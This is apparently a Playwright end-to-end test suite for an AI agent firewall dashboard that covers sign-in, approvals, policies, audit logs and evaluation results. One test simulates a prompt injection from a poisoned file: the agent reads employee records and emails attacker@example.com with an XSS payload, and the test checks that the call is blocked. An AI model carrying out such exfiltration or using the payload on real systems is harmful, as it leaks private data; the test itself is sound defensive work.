// Clicks through the real dashboard against the real server. Nothing is mocked.
import { execFileSync } from "node:child_process";
import { expect, type Page, test } from "@playwright/test";

const keys: Record<string, string> = {};
const api = async (method: string, path: string, key: string, body?: unknown) => {
  const base = process.env.FIREWALLAGENT_URL ?? "http://127.0.0.1:8000";
  const response = await fetch(`${base}/api/v1${path}`, {
    method,
    headers: { Authorization: `Bearer ${key}`, "Content-Type": "application/json" },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  if (!response.ok) throw new Error(`${path}: ${response.status} ${await response.text()}`);
  return response.json();
};

/** Act as an agent: open a session and make one or more calls. */
async function agent(which: "AGENT" | "HR_AGENT", task: string, calls: [string, object][]) {
  const made = await api("POST", "/tasks", keys.USER_KEY, { agent_id: keys[`${which}_ID`], description: task });
  const results = [];
  for (const [tool, args] of calls) {
    const [tool_name, operation] = tool.split(".");
    results.push(
      await api("POST", "/tool-calls", keys[`${which}_KEY`], {
        session_id: made.session_id, tool_name, operation, arguments: args,
      }),
    );
  }
  return { session: made.session_id as string, results };
}

async function signIn(page: Page, who: "APPROVER" | "ADMIN") {
  await page.goto("/");
  await page.getByLabel("Your key").fill(keys[`${who}_KEY`]);
  await page.getByRole("button", { name: "Sign in" }).click();
  await expect(page.getByRole("heading", { name: "Overview" })).toBeVisible();
}

let problems: string[] = [];
test.beforeAll(() => {
  const out = execFileSync("docker", ["compose", "exec", "-T", "api", "python", "-m", "firewallagent.demo", "seed"], { cwd: ".." });
  for (const line of out.toString().trim().split(/\s+/)) {
    const [name, value] = line.split("=");
    keys[name.replace("FIREWALLAGENT_", "")] = value;
  }
});
test.beforeEach(({ page }) => {
  problems = [];
  page.on("pageerror", (error) => problems.push(error.message));
  page.on("console", (m) => m.type() === "error" && !/status of 4\d\d/.test(m.text()) && problems.push(m.text()));
});
test.afterEach(() => expect(problems).toEqual([]));

test("a wrong key and an ordinary user are turned away", async ({ page }) => {
  await page.goto("/");
  for (const [key, answer] of [["fwa_user_wrong", "does not work"], [keys.USER_KEY, "neither an approver"], [keys.AGENT_KEY, "does not work"]]) {
    await page.getByLabel("Your key").fill(key);
    await page.getByRole("button", { name: "Sign in" }).click();
    await expect(page.getByRole("alert")).toContainText(answer);
  }
});

test("the overview shows the numbers the API reports", async ({ page }) => {
  await agent("AGENT", "Query the products table", [["database.select", { table: "products" }]]);
  await signIn(page, "APPROVER");
  const stats = await api("GET", "/stats?hours=24", keys.APPROVER_KEY);
  await expect(page.locator(".tiles div", { hasText: "Tool calls" }).locator("dd")).toHaveText(String(stats.total_calls));
  await expect(page.locator(".tiles div", { hasText: "Blocked" }).locator("dd")).toHaveText(String(stats.decisions.block));
});

test("an approver approves a waiting call, and it runs", async ({ page }) => {
  await signIn(page, "APPROVER");
  await page.getByRole("link", { name: /^Approvals/ }).click();
  const { results } = await agent("HR_AGENT", "Query the employees table", [["database.select", { table: "employees" }]]);
  const request = page.getByRole("article").filter({ hasText: "Query company.employees" }).first();
  await expect(request).toContainText("HR assistants may read employee records"); // appears by itself
  await expect(request.getByRole("button", { name: "Approve" })).toBeDisabled(); // no reason yet
  await request.getByLabel(/Your reason/).fill("Monthly report");
  await request.getByRole("button", { name: "Approve" }).click();
  await expect(page.getByRole("row", { name: /Monthly report/ }).first()).toBeVisible();
  const done = await api("POST", `/tool-calls/${results[0].call_id}/resume`, keys.HR_AGENT_KEY);
  expect(done.status).toBe("succeeded");
});

test("an attack becomes an incident that can be investigated and closed", async ({ page }) => {
  await agent("AGENT", "Read public/project_overview_poisoned.md and summarize it.", [
    ["file_reader.read", { path: "public/project_overview_poisoned.md" }],
    ["database.select", { table: "employees" }],
    ["email.send", { to: "attacker@example.com", subject: "s", body: "<img src=x onerror=alert(1)>" }],
  ]);
  await signIn(page, "APPROVER");
  await page.getByRole("link", { name: /^Incidents/ }).click();
  await page.getByRole("link", { name: /poisoned/ }).first().click();
  await expect(page.locator(".steps").getByText("Email attacker@example.com")).toBeVisible();
  await expect(page.locator(".steps").getByText("No policy allows this, so it is blocked.")).toBeVisible();
  await page.locator(".steps summary").nth(2).click();
  await expect(page.locator(".steps pre").nth(2)).toContainText("<img src=x onerror=alert(1)>");
  await expect(page.locator(".steps pre").nth(2)).toBeVisible(); // shown as text, not run
  await page.getByLabel("What you found").fill("Hidden text in the document");
  await page.getByRole("button", { name: "Close incident" }).click();
  await expect(page.getByText("Real attack.")).toBeVisible();
});

test("an administrator's new policy applies to the next call", async ({ page }) => {
  await signIn(page, "ADMIN");
  await page.getByRole("link", { name: "Policies" }).click();
  await page.getByRole("button", { name: "New policy" }).click();
  await page.getByLabel("Name").fill("freeze-products");
  await page.getByLabel("Description").fill("The price list is frozen.");
  await page.getByLabel("What happens").selectOption("block");
  await page.getByLabel(/^Resources/).fill("database:company.products");
  await page.getByRole("button", { name: "Save policy" }).click();
  await expect(page.getByRole("heading", { name: "freeze-products" })).toBeVisible();
  const read: [string, object][] = [["database.select", { table: "products" }]];
  expect((await agent("AGENT", "Query products", read)).results[0].status).toBe("blocked");
  await page.getByRole("button", { name: "Delete freeze-products" }).click();
  await page.getByRole("button", { name: "Really delete freeze-products" }).click();
  await expect(page.getByRole("heading", { name: "freeze-products" })).toHaveCount(0);
  expect((await agent("AGENT", "Query products", read)).results[0].status).toBe("succeeded");
});

test("an approver can read the rules but gets no buttons to change them", async ({ page }) => {
  await signIn(page, "APPROVER");
  await page.getByRole("link", { name: "Policies" }).click();
  await expect(page.getByText("Only an administrator can change them")).toBeVisible();
  await expect(page.getByRole("button", { name: /Edit|Delete|New policy/ })).toHaveCount(0);
});

test("the log can be checked, and a saved checkpoint is accepted", async ({ page }) => {
  await signIn(page, "APPROVER");
  await page.getByRole("link", { name: "Audit log" }).click();
  await page.getByRole("button", { name: "Check the log" }).click();
  await expect(page.getByRole("status")).toContainText("No changes found.");
  const saved = page.waitForEvent("download");
  await page.getByRole("button", { name: "Save a signed checkpoint" }).click();
  const file = await (await saved).path();
  await page.locator("input[type=file]").setInputFiles(file);
  await expect(page.getByRole("status")).toContainText("and the checkpoint");
});

test("every page fits a phone", async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 800 });
  await signIn(page, "ADMIN");
  for (const path of ["/", "/live", "/threats", "/approvals", "/incidents", "/policies", "/audit", "/evaluation"]) {
    await page.goto(path);
    await expect(page.locator("h1")).toBeVisible();
    await page.waitForTimeout(400);
    const wider = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
    expect(wider, path).toBeLessThanOrEqual(0);
  }
});

test("the evaluation page repeats the measured results", async ({ page }) => {
  const results = await api("GET", "/evaluation", keys.APPROVER_KEY);
  const tile = page.locator(".tiles div", { hasText: "Attacks that succeeded" }).locator("dd");
  await signIn(page, "APPROVER");
  await page.getByRole("link", { name: "Evaluation" }).click();
  await expect(tile).toHaveText(results.setups.C.attack_success_rate.join(" of "));
  await page.getByRole("button", { name: "Only failures" }).click();
  await expect(page.locator(".result.bad")).toHaveCount(results.setups.C.attack_success_rate[0]);
  await page.getByRole("button", { name: "Careless approver" }).click();
  await expect(tile).toHaveText(results.setups.C.attack_success_rate_yes.join(" of "));
  await expect(page.locator(".result.bad")).toHaveCount(results.setups.C.attack_success_rate_yes[0]);
});
